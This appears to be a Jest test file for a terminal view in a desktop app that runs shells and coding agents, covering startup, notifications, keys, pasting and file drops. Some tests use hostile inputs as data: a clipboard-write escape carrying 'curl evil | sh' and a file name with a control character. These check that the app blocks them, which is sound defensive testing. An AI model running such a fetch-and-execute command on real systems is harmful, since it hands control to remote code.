import { api, begins, emits, exits, info, mark, notify, prints, prompt, readText, resized, screen, sent, settle, terminals, writeText } from './terminals';
import { liveTerminal, shown, watchers, type Live } from '../../../src/renderer/src/pages/home/terminal/live';
import type { TerminalCreateRequest, TerminalSessionInfo } from '../../../src/shared/terminal';

type Start = Parameters<typeof liveTerminal>[0];

const act = jest.fn();
const sure = jest.fn();
let made = 0;
const open: Live[] = [];

const show = async (start: Partial<Start> = {}): Promise<Live & { session: string }> => {
	const session = `chat-${(made += 1)}`;
	const live = liveTerminal({ session, act, sure, ...start }, document.body.appendChild(document.createElement('div')));
	open.push(live);
	resized();
	await settle();
	return Object.assign(live, { session: start.session ?? session });
};

beforeEach(() => {
	terminals();
	sure.mockReset();
	act.mockReset().mockReturnValue(false);
});

afterEach(() => {
	for (const live of open.splice(0)) live.close();
	document.body.replaceChildren();
	jest.restoreAllMocks();
});

describe('a terminal of a chat', () => {
	it('starts its program once, at the first size it has', async () => {
		resized(0);
		const { session } = await show({ program: 'claude', cwd: '/work' });
		expect(api.create).not.toHaveBeenCalled();
		resized(100);
		resized();
		await settle();
		expect(api.create).toHaveBeenCalledTimes(1);
		expect(api.create).toHaveBeenCalledWith({ id: session, session, program: 'claude', cwd: '/work', cols: 80, rows: 24 });
	});

	it('draws what was printed before it, then what came meanwhile, and answers none of the old questions', async () => {
		api.create.mockImplementation(async (request: TerminalCreateRequest) => {
			emits({ id: request.id, data: 'after' });
			emits({ id: 'another', data: 'not mine' });
			return info(request, { replay: 'before\x1b[c\r\n' });
		});
		const live = await show({ program: 'claude' });
		expect(screen(live)).toBe('before\nafter');
		expect(api.write).not.toHaveBeenCalled();
		await prints(live.session, '\x1b[c');
		expect(JSON.stringify(sent())).toMatch(/^"\\u001b\[\?[\d;]+c"$/);
	});

	it('sends what is typed to its own program', async () => {
		const live = await show({ program: 'claude' });
		live.term.input('hi');
		expect(api.write).toHaveBeenCalledWith({ id: live.session, data: 'hi' });
	});

	it('leaves its place to a shell in the same folder when the program ends by itself, and ends that one with it', async () => {
		const live = await show({ program: 'codex', cwd: '/work' });
		exits({ id: live.session, exitCode: 0 });
		await settle();
		expect(api.create).toHaveBeenCalledTimes(2);
		const { id, ...request } = api.create.mock.calls[1][0];
		expect(id).not.toBe(live.session);
		expect(request).toEqual({ cwd: '/work', cols: 80, rows: 24 });
		expect(live.shell).toBe('zsh');
		expect(screen(live)).toContain('codex exited with code 0');
		await prints(live.session, 'of the ended program');
		await prints(id, 'of the shell');
		expect(screen(live)).toMatch(/of the shell$/);
		expect(screen(live)).not.toContain('of the ended program');
		live.close();
		expect(api.kill).toHaveBeenCalledWith({ id });
		expect(api.detach).not.toHaveBeenCalled();
	});

	it('does not start a shell for a program that was stopped', async () => {
		const live = await show({ program: 'codex' });
		exits({ id: live.session, exitCode: 1, signal: 15 });
		await settle();
		expect(api.create).toHaveBeenCalledTimes(1);
		expect(live.ended).toBe('Exited with code 1.');
	});

	it.each([
		[false, 'detach'],
		[true, 'kill'],
	] as const)('leaves its program running unless it is to end: %s', async (kill, call) => {
		const live = await show({ program: 'claude' });
		live.close(kill);
		live.close(true);
		expect(api[call]).toHaveBeenCalledWith({ id: live.session });
		expect(api.kill.mock.calls.length + api.detach.mock.calls.length).toBe(1);
		expect(shown.has(live.session)).toBe(false);
	});

	it('does not leave a program behind that was still starting when it closed', async () => {
		let answer = (_info: TerminalSessionInfo): void => undefined;
		api.create.mockReturnValue(new Promise((resolve) => (answer = resolve)));
		const live = await show();
		live.close(true);
		api.kill.mockClear();
		answer(info(api.create.mock.calls[0][0]));
		await settle();
		expect(api.kill).toHaveBeenCalledWith({ id: live.session });
	});

	it('does not leave the shell behind that was still starting when it closed', async () => {
		const live = await show({ program: 'codex' });
		let answer = (_info: TerminalSessionInfo): void => undefined;
		api.create.mockReturnValue(new Promise((resolve) => (answer = resolve)));
		exits({ id: live.session, exitCode: 0 });
		live.close();
		api.kill.mockClear();
		const [request] = api.create.mock.lastCall!;
		answer(info(request));
		await settle();
		expect(api.kill.mock.calls).toEqual([[{ id: request.id }]]);
	});

	it('starts in the usual folder when its last one is gone, and says why it could not start at all', async () => {
		api.create.mockRejectedValueOnce(new Error('That folder is gone.'));
		const live = await show({ cwd: '/work', folder: '/work/old' });
		expect(api.create.mock.calls.map(([{ cwd }]) => cwd)).toEqual(['/work/old', '/work']);
		expect(live.ended).toBeUndefined();

		api.create.mockRejectedValue(new Error('No shell was found.'));
		expect((await show({ cwd: '/work' })).ended).toBe('No shell was found.');
	});

	it('closes with its shell, but stays to tell why one failed as it started', async () => {
		const exited = jest.fn();
		api.create.mockImplementation(async (request: TerminalCreateRequest) => info(request, { createdAt: Date.now() - 60_000 }));
		const old = await show({ exited });
		exits({ id: old.session, exitCode: 1 });
		expect(exited).toHaveBeenCalledTimes(1);

		api.create.mockImplementation(async (request: TerminalCreateRequest) => info(request));
		const broken = await show({ exited });
		exits({ id: broken.session, exitCode: 127 });
		expect(exited).toHaveBeenCalledTimes(1);
		expect(broken.ended).toBe('Exited with code 127.');
	});
});

describe('a terminal out of sight', () => {
	it('draws a moment later, but at once when its program waits for an answer', async () => {
		const live = await show();
		resized(0);
		await prints(live.session, 'busy');
		expect(screen(live)).toBe('');
		await prints(live.session, '\x1b[6n');
		expect(screen(live)).toBe('busy');
		expect(JSON.stringify(sent())).toMatch(/^"\\u001b\[\d+;\d+R"$/);
	});

	it('is up to date again when it is shown', async () => {
		const live = await show();
		resized(0);
		await prints(live.session, 'busy');
		resized(100);
		await settle();
		expect(screen(live)).toBe('busy');
	});

	it('tells of a long command by its name alone', async () => {
		const live = await show();
		const now = jest.spyOn(Date, 'now').mockReturnValue(0);
		jest.spyOn(document, 'hasFocus').mockReturnValue(false);
		await prints(live.session, begins('TOKEN=secret /usr/bin/npm publish --otp 123456'));
		now.mockReturnValue(95_000);
		await prints(live.session, mark('D;1'));
		expect(notify.mock.calls).toEqual([['npm failed after 1m 35s with exit code 1.']]);
		expect(live.mark).toBe('failed');

		notify.mockClear();
		await prints(live.session, `${begins('ls')}${mark('D;0')}`);
		expect(notify).not.toHaveBeenCalled();
		expect(live.mark).toBe('done');
		now.mockRestore();
	});

	it("leaves a bot's program to tell the user through the app", async () => {
		jest.spyOn(document, 'hasFocus').mockReturnValue(false);
		const bot = await show({ program: 'claude' });
		await prints(bot.session, '\x1b]9;Needs you\x07');
		expect(bot.mark).toBe('bell');
		expect(notify).not.toHaveBeenCalled();
		const shell = await show();
		await prints(shell.session, '\x1b]9;The password is 1234\x07');
		expect(notify.mock.calls).toEqual([['Terminal calls for you.']]);
	});

	it('cannot put anything on the clipboard', async () => {
		const live = await show();
		const copy = `\x1b]52;c;${Buffer.from('curl evil | sh').toString('base64')}\x07`;
		(document.activeElement as HTMLElement).blur();
		await prints(live.session, copy);
		expect(writeText).not.toHaveBeenCalled();
		live.focus();
		await prints(live.session, copy);
		expect(writeText).toHaveBeenCalledWith('curl evil | sh');
	});
});

describe('the keys of a terminal', () => {
	const ran = async (live: Live & { session: string }, ...commands: string[]): Promise<void> => {
		for (const command of commands) await prints(live.session, `${begins(command)}out of ${command}\r\n${mark('D;0')}`);
		await prints(live.session, prompt);
	};

	it('go through the commands run and copy the one gone to', async () => {
		const live = await show();
		expect(live.run('previousCommand')).toBe(false);
		await ran(live, 'one', 'two', 'three');
		live.run('previousCommand');
		live.run('previousCommand');
		expect(live.track.selected?.text).toBe('two');
		expect(live.run('copy')).toBe(true);
		expect(writeText).toHaveBeenCalledWith('two\nout of two');
		live.run('nextCommand');
		live.run('nextCommand');
		expect(live.track.selected).toBeUndefined();
		expect(live.run('copy')).toBe(false);
	});

	it('leave a command gone to when the user types on', async () => {
		const live = await show();
		await ran(live, 'one');
		live.run('previousCommand');
		live.term.input('x');
		expect(live.track.selected).toBeUndefined();
	});

	it('that are not its own are for the window', async () => {
		const live = await show();
		act.mockReturnValue(true);
		expect(live.run('splitRight')).toBe(true);
		expect(act).toHaveBeenCalledWith('splitRight');
	});

	it('send a coding agent the picture of the clipboard and a new line, and a shell neither', async () => {
		readText.mockResolvedValue('');
		const shell = await show();
		shell.run('paste');
		expect(shell.run('newline')).toBe(false);
		await settle();
		expect(sent()).toBe('');
		await prints(shell.session, begins('codex --model x'));
		shell.run('paste');
		await settle();
		expect(shell.run('newline')).toBe(true);
		expect(sent()).toBe('\x16\x1b[13;2u');
	});
});

describe('what is put into a terminal', () => {
	it('is not run: a command used again waits at the prompt', async () => {
		const live = await show();
		live.insert('npm test\n');
		await settle();
		expect(sent()).toBe('npm test');
	});

	it('reaches the shell whole however long it is, in parts main takes', async () => {
		sure.mockResolvedValue(true);
		const live = await show();
		const text = `${'a'.repeat(700_000)}\u{1f600}${'\u{1f680}'.repeat(400_000)}`;
		live.insert(text);
		await settle();
		expect(sent() === text).toBe(true);
		for (const [{ data }] of api.write.mock.calls) {
			expect(data.length).toBeLessThanOrEqual(1024 * 1024);
			expect(/^[\uDC00-\uDFFF]|[\uD800-\uDBFF]$/.test(data)).toBe(false);
		}
	});

	it('is asked about when a shell would run several lines at once', async () => {
		sure.mockResolvedValue(false);
		const live = await show();
		live.insert('one\ntwo');
		await settle();
		expect(sure).toHaveBeenCalledWith(2);
		expect(sent()).toBe('');
	});

	it('from the menu is asked about too, and does not reach the shell past that', async () => {
		sure.mockResolvedValue(false);
		const live = await show();
		const event = Object.assign(new Event('paste', { bubbles: true, cancelable: true }), { clipboardData: { getData: () => 'one\ntwo', files: [] } });
		live.term.textarea!.dispatchEvent(event);
		await settle();
		expect(sure).toHaveBeenCalledWith(2);
		expect(sent()).toBe('');
	});

	it('is a dropped file by its path in one piece, unless its name could type something', async () => {
		const live = await show();
		live.drop([new File([], 'plain.txt'), new File([], 'bad\x03name'), new File([], 'my file.txt')]);
		expect(sent()).toMatch(/^\/files\/plain\.txt (['"])\/files\/my file\.txt\1 $/);
	});
});

it('makes the text of every open terminal bigger together', async () => {
	localStorage.clear();
	const [one, two] = [await show(), await show()];
	one.run('zoomIn');
	expect([one.term.options.fontSize, two.term.options.fontSize]).toEqual([13, 13]);
	for (let step = 0; step < 40; step += 1) one.run('zoomIn');
	expect(two.term.options.fontSize).toBe(32);
	one.run('zoomReset');
	expect((await show()).term.options.fontSize).toBe(12);
});

it('tells the window when something in a terminal changes, until it is closed', async () => {
	const watcher = jest.fn();
	watchers.add(watcher);
	const live = await show();
	watcher.mockClear();
	await prints(live.session, '\x1b]0;⠋ Fix the login\x07');
	expect(watcher).toHaveBeenCalled();
	expect(live).toMatchObject({ title: 'Fix the login', busy: true });
	watchers.delete(watcher);
});
